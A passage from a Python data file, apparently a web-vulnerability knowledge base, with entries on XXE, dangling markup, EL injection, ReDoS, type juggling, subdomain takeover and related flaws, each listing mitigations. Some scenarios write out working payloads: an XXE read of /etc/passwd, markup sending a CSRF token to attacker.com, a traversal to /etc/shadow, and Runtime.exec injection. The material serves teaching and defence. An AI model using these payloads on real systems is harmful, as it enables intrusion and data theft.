        "references": ["https://owasp.org/www-project-web-security-testing-guide/"],
    },

    # ── Username Enumeration ──────────────────────────────────────────────────
    {
        "slug": "username-enumeration",
        "title": "Username Enumeration",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Low",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "authentication", "information-disclosure"],
        "description": (
            "Username enumeration occurs when an application reveals whether a specific account exists through "
            "different responses to valid versus invalid usernames. This can manifest via different error messages "
            "('Invalid password' vs 'Account not found'), response time differences (password hashing only occurs "
            "for valid accounts), HTTP status codes, redirect behaviour, or account lockout differences. "
            "Enumeration enables targeted brute force attacks by confirming which usernames are valid before "
            "attempting password attacks."
        ),
        "impact": (
            "Enables targeted credential stuffing and brute force attacks against confirmed valid accounts, "
            "reduces the search space for attackers significantly, facilitates phishing by confirming target "
            "email addresses, and can expose PII if account existence reveals sensitive membership information "
            "(e.g., confirming someone is a patient of a medical site)."
        ),
        "mitigations": [
            "Return identical error messages and response codes for invalid username and invalid password.",
            "Use a dummy password hash operation for non-existent accounts to normalise response timing.",
            "Implement rate limiting on authentication endpoints regardless of username validity.",
            "Use email-based authentication flows that send a confirmation message without revealing account existence.",
            "Apply CAPTCHA after N failed attempts to prevent automated enumeration.",
        ],
        "cwe_ids": ["CWE-204", "CWE-203"],
        "owasp_refs": ["OWASP A07:2021 - Identification and Authentication Failures"],
        "cve_ids": [],
        "scenario": None,
        "references": ["https://portswigger.net/web-security/authentication/password-based/lab-username-enumeration-via-different-responses"],
    },

    # ── Padding Oracle ────────────────────────────────────────────────────────
    {
        "slug": "padding-oracle-attack",
        "title": "Padding Oracle Attack",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "cryptography", "advanced", "decryption"],
        "description": (
            "A padding oracle attack exploits applications that use block cipher encryption in CBC mode and "
            "reveal whether decryption padding is valid via different error responses, timing differences, or "
            "behaviour changes. The attacker submits modified ciphertext and observes the oracle's response "
            "to iteratively decrypt arbitrary ciphertext without the key. This technique can also be used to "
            "encrypt arbitrary plaintext. Padding oracle attacks affect ASP.NET ViewState, encrypted cookies, "
            "and any CBC-mode encrypted data processed server-side."
        ),
        "impact": (
            "Decryption of any ciphertext encrypted with the vulnerable key — including session tokens, "
            "encrypted cookies, ViewState data, and other CBC-encrypted server-side values. Can also forge "
            "valid encrypted values, enabling authentication bypass and privilege escalation."
        ),
        "mitigations": [
            "Use authenticated encryption (AES-GCM, AES-CCM, ChaCha20-Poly1305) instead of CBC mode — authentication prevents oracle exploitation.",
            "Use encrypt-then-MAC (HMAC applied after encryption) to detect ciphertext tampering before decryption.",
            "Return uniform error responses — never distinguish between padding errors and other decryption failures.",
            "Ensure error response timing is uniform regardless of whether padding validation succeeds or fails.",
            "Use framework-provided encryption mechanisms that implement authenticated encryption by default.",
        ],
        "cwe_ids": ["CWE-327", "CWE-209"],
        "owasp_refs": ["OWASP A02:2021 - Cryptographic Failures"],
        "cve_ids": ["CVE-2010-3332"],
        "scenario": (
            "An ASP.NET app uses CBC-encrypted ViewState. When invalid padding occurs, it returns HTTP 500. "
            "When valid padding but invalid MAC occurs, it returns HTTP 200 with an error message. "
            "This oracle allows decryption of the ViewState and forging of valid ViewState tokens, "
            "enabling remote code execution via the ObjectStateFormatter deserialization gadget."
        ),
        "references": ["https://learn.microsoft.com/en-us/security-updates/securityadvisories/2010/2416728"],
    },

    # ── Insecure Randomness ───────────────────────────────────────────────────
    {
        "slug": "insecure-randomness",
        "title": "Insecure Randomness / Weak PRNG",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "cryptography"],
        "description": (
            "Insecure randomness occurs when applications use predictable or weak pseudo-random number generators "
            "(PRNGs) for security-sensitive values such as session tokens, CSRF tokens, password reset tokens, "
            "encryption keys, and OTP codes. Functions like Math.random() (JavaScript), rand() (PHP/C), "
            "java.util.Random, and Python's random module are deterministic given the seed and should never "
            "be used for security purposes. If the seed or state can be determined from observable outputs, "
            "all past and future values become predictable."
        ),
        "impact": (
            "Prediction of session tokens enabling session hijacking, prediction of password reset tokens "
            "enabling account takeover, prediction of CSRF tokens enabling CSRF bypass, and forging of "
            "any security token generated with the predictable PRNG."
        ),
        "mitigations": [
            "Use cryptographically secure PRNGs: secrets.token_bytes() (Python), crypto.randomBytes() (Node.js), SecureRandom (Java), openssl_random_pseudo_bytes() (PHP).",
            "Use sufficient entropy for all security tokens — minimum 128 bits (16 bytes) for session tokens.",
            "Never seed PRNGs with predictable values (timestamps, PIDs, sequential IDs).",
            "Audit all uses of Math.random(), rand(), Random(), and random module in security contexts.",
            "Generate tokens server-side — never derive security values from client-observable data.",
        ],
        "cwe_ids": ["CWE-338", "CWE-330"],
        "owasp_refs": ["OWASP A02:2021 - Cryptographic Failures"],
        "cve_ids": [],
        "scenario": (
            "A PHP app generates password reset tokens: md5(time() . $username). "
            "The attacker knows the approximate time the reset was requested (visible in the email timestamp). "
            "They brute-force time() ± 5 seconds and compute all possible tokens, finding the valid one "
            "in under 10,000 requests."
        ),
        "references": ["https://cheatsheetseries.owasp.org/cheatsheets/Cryptographic_Storage_Cheat_Sheet.html"],
    },

    # ── Type Juggling ─────────────────────────────────────────────────────────
    {
        "slug": "php-type-juggling",
        "title": "PHP Type Juggling (Loose Comparison)",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "php", "authentication-bypass"],
        "description": (
            "PHP's loose comparison operator (==) performs type coercion before comparison, leading to "
            "counter-intuitive results that can be exploited for security bypass. Notable juggling behaviours "
            "include: '0e123' == '0e456' (both evaluate to 0 in scientific notation), true == 'any_string', "
            "0 == 'non-numeric_string', and json null/true being coerced to unexpected types. Hash comparison "
            "vulnerabilities using == instead of === allow 'magic hash' collisions where SHA1/MD5 hashes "
            "starting with '0e' compare equal."
        ),
        "impact": (
            "Authentication bypass by supplying values that loose-compare as equal to expected values, "
            "password hash bypass using 'magic hash' collisions where 0e-prefixed hashes compare as equal, "
            "and bypassing security checks that use == for comparison of security tokens."
        ),
        "mitigations": [
            "Use strict comparison (===) for all security-sensitive comparisons — never loose comparison (==).",
            "Use password_verify() for password comparisons — it uses constant-time comparison without type juggling.",
            "Use hash_equals() for comparing security tokens to prevent both type juggling and timing attacks.",
            "Explicitly cast types before comparison: if ((int)$input === $expected) rather than if ($input == $expected).",
            "Apply PHP static analysis tools (PHPStan, Psalm) that flag loose comparisons in security contexts.",
        ],
        "cwe_ids": ["CWE-704", "CWE-287"],
        "owasp_refs": ["OWASP A07:2021 - Identification and Authentication Failures"],
        "cve_ids": [],
        "scenario": (
            "A login check: if ($row['password'] == $submitted_password). "
            "The stored hash is: 0e462097431906509019562988736854 (MD5 of 'QNKCDZO', starts with 0e). "
            "An attacker submits any password whose MD5 also starts with 0e — PHP evaluates both as float 0 "
            "and the comparison returns true, granting authentication without the correct password."
        ),
        "references": ["https://owasp.org/www-pdf-archive/PHPMagicTricks-TypeJuggling.pdf"],
    },

    # ── Regex DoS ─────────────────────────────────────────────────────────────
    {
        "slug": "regex-denial-of-service",
        "title": "Regular Expression Denial of Service (ReDoS)",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Medium",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "dos", "regex"],
        "description": (
            "ReDoS exploits catastrophic backtracking in vulnerable regular expressions — patterns with nested "
            "quantifiers or ambiguous alternations that take exponential time to match (or reject) certain "
            "inputs. An attacker submits a specially crafted string that triggers worst-case regex evaluation, "
            "consuming 100% CPU and causing the application thread to hang indefinitely. A single malicious "
            "request can cause denial of service against a single-threaded or resource-constrained service."
        ),
        "impact": (
            "Denial of service — a single request can block an application thread for seconds to hours, "
            "depending on input length. In Node.js single-threaded environments, this blocks the entire "
            "event loop. In Java/Python, it can exhaust thread pools under moderate request rates."
        ),
        "mitigations": [
            "Audit regexes using tools like vuln-regex-detector, safe-regex, or RXXR2 to identify catastrophic backtracking.",
            "Rewrite vulnerable patterns to avoid nested quantifiers and ambiguous alternations.",
            "Apply input length limits before regex evaluation to bound worst-case execution time.",
            "Use regex with timeout support or run regex evaluation in a separate thread with a timeout.",
            "Consider using a DFA-based regex engine (RE2/Hyperscan) that guarantees linear time matching.",
        ],
        "cwe_ids": ["CWE-1333"],
        "owasp_refs": ["OWASP A04:2021 - Insecure Design"],
        "cve_ids": ["CVE-2021-23362"],
        "scenario": (
            "An email validator uses: /^([a-zA-Z0-9])(([-.]|[_]+)?([a-zA-Z0-9]+))*(@){1}[a-z0-9]+[.]{1}(([a-z]{2,3})|([a-z]{2,3}[.]{1}[a-z]{2,3}))$/. "
            "An attacker submits: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa! "
            "The backtracking causes the regex to run for 30+ seconds, hanging the request thread."
        ),
        "references": ["https://owasp.org/www-community/attacks/Regular_expression_Denial_of_Service_-_ReDoS"],
    },

    # ── Dangling Markup ───────────────────────────────────────────────────────
    {
        "slug": "dangling-markup-injection",
        "title": "Dangling Markup Injection",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Medium",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "xss-bypass", "csp-bypass"],
        "description": (
            "Dangling markup injection is used to exfiltrate data from pages where script execution is blocked "
            "by CSP. By injecting an unclosed HTML attribute (e.g., <img src='//attacker.com?), the browser "
            "treats subsequent page content as the attribute value, sending it to the attacker's server as "
            "part of the request URL. This captures CSRF tokens, sensitive form values, and other page content "
            "without executing any JavaScript. It is a technique to bypass strict CSP policies that block scripts."
        ),
        "impact": (
            "Exfiltration of CSRF tokens from protected pages, capturing sensitive form fields from rendered pages, "
            "stealing anti-CSRF nonces visible in HTML source, and exfiltrating other sensitive content rendered "
            "on the page — all without JavaScript execution and in pages protected by strict CSP."
        ),
        "mitigations": [
            "Implement CSP with object-src 'none' and base-uri 'self' to prevent base tag injection that enables dangling markup.",
            "Encode HTML attribute delimiters (' and \") when reflecting user data in attribute contexts.",
            "Apply a CSP that restricts img-src and other resource-fetching directives to trusted domains.",
            "Use the nonce-based CSP approach and include form tokens in nonce-protected scripts rather than hidden fields.",
            "Audit reflected parameters for injection into HTML attribute contexts without proper quoting.",
        ],
        "cwe_ids": ["CWE-79", "CWE-116"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A CSP blocks all scripts but user input is reflected unescaped in an HTML attribute. "
            "Injecting: '><img src='//attacker.com/log? causes the browser to request the attacker's URL "
            "with subsequent page HTML (including CSRF token) appended as part of the URL, "
            "exfiltrating the token without executing JavaScript."
        ),
        "references": ["https://portswigger.net/web-security/cross-site-scripting/dangling-markup"],
    },

    # ── Information Disclosure ────────────────────────────────────────────────
    {
        "slug": "directory-listing",
        "title": "Directory Listing Enabled",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Low",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "information-disclosure", "misconfiguration"],
        "description": (
            "Directory listing (directory browsing) is a web server feature that displays the contents of a "
            "directory when no index file exists. When enabled, it reveals all files in the directory tree — "
            "including backup files, configuration files, source code, database dumps, log files, and "
            "unreferenced resources that developers may assume are inaccessible. Directory listing is a "
            "common finding on misconfigured Apache and Nginx servers."
        ),
        "impact": (
            "Exposure of sensitive files not intended for public access — configuration files with database "
            "credentials, application source code, backup archives containing entire codebases, log files "
            "with sensitive operational data, and any file present in the web root that lacks direct links."
        ),
        "mitigations": [
            "Disable directory listing in web server configuration: Options -Indexes (Apache), autoindex off (Nginx).",
            "Ensure an index file (index.html, index.php) exists in every public-facing directory.",
            "Move sensitive files (configs, backups, logs) outside the web root entirely.",
            "Implement web server access controls to restrict access to specific directory paths.",
            "Regularly scan the web root for sensitive files that should not be publicly accessible.",
        ],
        "cwe_ids": ["CWE-548"],
        "owasp_refs": ["OWASP A05:2021 - Security Misconfiguration"],
        "cve_ids": [],
        "scenario": None,
        "references": ["https://owasp.org/www-project-web-security-testing-guide/"],
    },
    {
        "slug": "exposed-backup-files",
        "title": "Exposed Backup and Temporary Files",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "information-disclosure"],
        "description": (
            "Developers commonly create backup copies of files in web-accessible directories with predictable "
            "naming conventions (.bak, .old, .orig, .swp, ~, .zip, .tar.gz). Text editors (vim, emacs) create "
            "swap files (.swp, .swo) in the working directory. Version control systems (.git, .svn) store "
            "repositories in web-accessible locations. These files expose application source code, database "
            "connection strings, API keys, and historical credential data to unauthenticated access."
        ),
        "impact": (
            "Source code disclosure reveals application logic, authentication mechanisms, SQL queries, and "
            "hardcoded credentials. Exposed .git repositories allow full repository cloning. Database dump "
            "files expose complete data sets. Configuration backups expose credentials for all connected services."
        ),
        "mitigations": [
            "Configure web server to deny access to common backup file extensions (.bak, .old, .orig, .swp, ~).",
            "Never store backup files in the web root — use out-of-band backup storage.",
            "Add .git, .svn, .env to web server deny rules to prevent repository access.",
            "Scan the web root periodically for accidentally committed or created backup files.",
            "Use .gitignore to prevent committing backup/temporary files to repositories served via web root.",
        ],
        "cwe_ids": ["CWE-530", "CWE-538"],
        "owasp_refs": ["OWASP A05:2021 - Security Misconfiguration"],
        "cve_ids": [],
        "scenario": (
            "A developer edits config.php in the web root with vim, creating config.php.swp. "
            "An attacker requests /config.php.swp and downloads the vim swap file containing the full "
            "source of config.php — including DB_PASSWORD, AWS_SECRET_KEY, and API credentials."
        ),
        "references": ["https://owasp.org/www-project-web-security-testing-guide/"],
    },

    # ── XXE via SVG ───────────────────────────────────────────────────────────
    {
        "slug": "xxe-svg-upload",
        "title": "XXE via SVG File Upload",
        "parent_slug": "xxe",
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "xml", "xxe", "file-upload"],
        "description": (
            "SVG (Scalable Vector Graphics) files are XML-based and are processed by XML parsers when uploaded "
            "or rendered server-side. When an application accepts SVG uploads (profile pictures, design assets) "
            "and processes them through an XML parser with external entity processing enabled, an attacker can "
            "embed XXE payloads within the SVG file. This bypasses file type checks that only verify the "
            "Content-Type or file extension, as SVG is a legitimate image format."
        ),
        "impact": (
            "File read, SSRF, and out-of-band data exfiltration via XXE within the SVG processing pipeline. "
            "Also enables stored XSS when SVG files are rendered directly in the browser without the "
            "Content-Type: image/svg+xml header, as browsers may execute embedded JavaScript in SVG."
        ),
        "mitigations": [
            "Disable external entity processing in SVG/XML parsers used for image processing.",
            "Validate SVG content against a strict schema and reject files containing DOCTYPE or ENTITY declarations.",
            "Serve SVG files with Content-Disposition: attachment to prevent browser-side rendering and JS execution.",
            "Use a dedicated SVG sanitiser library to strip potentially harmful content before storage.",
            "Process uploaded images through rasterisation (convert to PNG/JPEG) to neutralise embedded XML payloads.",
        ],
        "cwe_ids": ["CWE-611", "CWE-434"],
        "owasp_refs": ["OWASP A05:2021 - Security Misconfiguration"],
        "cve_ids": [],
        "scenario": (
            "A profile picture upload accepts SVG. An attacker uploads an SVG containing: "
            "<?xml version='1.0'?><!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><svg>&xxe;</svg>. "
            "The server renders the SVG via an XML parser, reads /etc/passwd, and returns its contents in the response."
        ),
        "references": ["https://portswigger.net/web-security/xxe"],
    },

    # ── Insecure Direct Object Reference — File Download ─────────────────────
    {
        "slug": "insecure-file-download",
        "title": "Insecure Direct File Download",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "access-control", "file-access"],
        "description": (
            "Insecure file download vulnerabilities occur when file download endpoints accept user-controlled "
            "filenames or paths without verifying that the requesting user is authorised to access the specific "
            "file, and without validating that the path doesn't traverse outside the intended directory. This "
            "combines IDOR (downloading other users' files by guessing names/IDs) with path traversal (escaping "
            "the intended directory). Predictable filename patterns (user_id_document.pdf) facilitate enumeration."
        ),
        "impact": (
            "Unauthorised access to other users' private files — financial documents, medical records, "
            "personal identification, confidential reports. Combined with path traversal, arbitrary server "
            "file read including configuration files, credentials, and source code."
        ),
        "mitigations": [
            "Implement authorisation checks on every file download — verify the requesting user owns the requested file.",
            "Use opaque, random identifiers for file references rather than predictable filenames or user-linked names.",
            "Canonicalise all file paths and verify they remain within the intended base directory.",
            "Store user files outside the web root with access mediated entirely through application code.",
            "Log all file download events and alert on enumeration patterns.",
        ],
        "cwe_ids": ["CWE-639", "CWE-22"],
        "owasp_refs": ["OWASP A01:2021 - Broken Access Control"],
        "cve_ids": [],
        "scenario": (
            "A document download endpoint: /download?file=report_1042.pdf. "
            "An attacker iterates: report_1041.pdf, report_1040.pdf, etc., downloading other users' reports. "
            "Further, /download?file=../../../../etc/shadow via path traversal reads system files."
        ),
        "references": ["https://owasp.org/www-project-web-security-testing-guide/"],
    },

    # ── Insecure Password Reset Flow ──────────────────────────────────────────
    {
        "slug": "insecure-password-reset",
        "title": "Insecure Password Reset Flow",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "authentication", "account-takeover", "scenario"],
        "description": (
            "Password reset implementations commonly contain vulnerabilities that enable account takeover: "
            "weak/predictable reset tokens (short numeric OTPs brute-forced, timestamp-seeded tokens), "
            "tokens not expiring after use or after a short time window, reset tokens delivered via insecure "
            "channels (URL parameters logged in referrer headers), reset links valid after password has been "
            "changed, and user enumeration via different responses for registered vs unregistered emails."
        ),
        "impact": (
            "Account takeover — an attacker can reset any user's password and gain full account access. "
            "Depending on the specific vulnerability: brute-forcing short tokens, reusing expired tokens, "
            "stealing tokens from headers/logs, or using Host header injection to redirect reset emails."
        ),
        "mitigations": [
            "Generate cryptographically random reset tokens of at least 128 bits using a CSPRNG.",
            "Expire reset tokens after 15 minutes and immediately after first use.",
            "Invalidate all previous reset tokens when a new one is requested.",
            "Rate limit and lock out reset requests after 5 attempts to prevent brute force.",
            "Send reset links via email only, never in URL parameters, and include the token in the URL path rather than query parameters (reduces referrer leakage).",
        ],
        "cwe_ids": ["CWE-640", "CWE-330"],
        "owasp_refs": ["OWASP A07:2021 - Identification and Authentication Failures"],
        "cve_ids": [],
        "scenario": (
            "A password reset sends a 6-digit numeric OTP with no rate limiting and a 30-minute expiry. "
            "An attacker requests a reset for admin@company.com and brute-forces all 1,000,000 "
            "possible 6-digit values at 100 req/sec — succeeds in ~2.8 hours without any lockout."
        ),
        "references": ["https://cheatsheetseries.owasp.org/cheatsheets/Forgot_Password_Cheat_Sheet.html"],
    },

    # ── Subdomain Takeover (web context) ─────────────────────────────────────
    {
        "slug": "subdomain-takeover-web",
        "title": "Subdomain Takeover via Defunct Cloud Service",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "network"],
        "tags": ["pentest", "bugbounty", "dns", "subdomain", "cloud"],
        "description": (
            "Subdomain takeover occurs when a CNAME record points to a cloud resource (GitHub Pages, S3, Heroku, "
            "Netlify, Azure, Shopify, Fastly) that has been deprovisioned, making the cloud hostname claimable "
            "by anyone. An attacker claims the unclaimed cloud hostname, configures it to respond for the "
            "target subdomain, and hosts arbitrary content under the victim organisation's trusted subdomain. "
            "The exploitability and impact varies by service — some allow HTTPS, some allow cookies scoped to "
            "the parent domain."
        ),
        "impact": (
            "Phishing under a trusted domain, stealing cookies scoped to .victim.com, bypassing CSP policies "
            "that allowlist *.victim.com, delivering malware from a trusted domain, and performing CORS "
            "origin bypass if the victim application allowlists *.victim.com."
        ),
        "mitigations": [
            "Remove CNAME records immediately when decommissioning cloud services.",
            "Implement a DNS record audit process — scan for dangling CNAMEs pointing to unclaimed hostnames monthly.",
            "Use tools like SubOver, Subjack, or nuclei to continuously monitor for takeable subdomains.",
            "Scope sensitive cookies to specific subdomains rather than .domain.com to limit takeover impact.",
            "Monitor for unexpected TLS certificate issuance for your domain via Certificate Transparency logs.",
        ],
        "cwe_ids": ["CWE-350"],
        "owasp_refs": ["OWASP A05:2021 - Security Misconfiguration"],
        "cve_ids": [],
        "scenario": (
            "docs.company.com CNAME → company.github.io (deleted GitHub Pages site). "
            "An attacker creates a GitHub account and registers company.github.io, "
            "hosting a credential phishing page. All users visiting docs.company.com "
            "see the attacker's page on the legitimate company subdomain."
        ),
        "references": ["https://0xpatrik.com/subdomain-takeover/"],
    },

    # ── Expression Language Injection ─────────────────────────────────────────
    {
        "slug": "expression-language-injection",
        "title": "Expression Language Injection (EL Injection)",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web"],
        "tags": ["pentest", "rce", "java", "injection"],
        "description": (
            "Expression Language Injection (EL Injection) occurs when user input is processed by a Java EL "
            "interpreter (JSF, Spring, Struts, Spring MVC) without proper sanitisation. Java EL allows "
            "access to Java runtime objects and method invocation via expressions like ${Runtime.exec()}. "
            "When user input flows into an EL evaluation context — via error messages, JSF component attributes, "
            "Spring View templates, or annotation values — an attacker can execute arbitrary Java code and "
            "achieve remote code execution."
        ),
        "impact": (
            "Remote code execution via Java Expression Language evaluation — full server compromise with "
            "the privileges of the Java application server process."
        ),
        "mitigations": [
            "Never pass user input directly to EL evaluation functions or template contexts.",
            "Apply input validation rejecting ${, #{, and T() patterns from user input.",
            "Use a WAF rule to detect EL injection probes and common payload patterns.",
            "Upgrade to Spring/Struts versions with EL injection patches applied.",
            "Run the Java application with a SecurityManager restricting process execution capabilities.",
        ],
        "cwe_ids": ["CWE-917"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": ["CVE-2011-2730", "CVE-2013-2186"],
        "scenario": (
            "A Spring MVC app reflects error messages: 'Error: ' + userInput in a Spring view. "
            "An attacker submits: ${Runtime.getRuntime().exec('id')} "
            "The Spring EL evaluator processes the expression and executes the OS command."
        ),
        "references": ["https://owasp.org/www-project-web-security-testing-guide/"],
    },
]
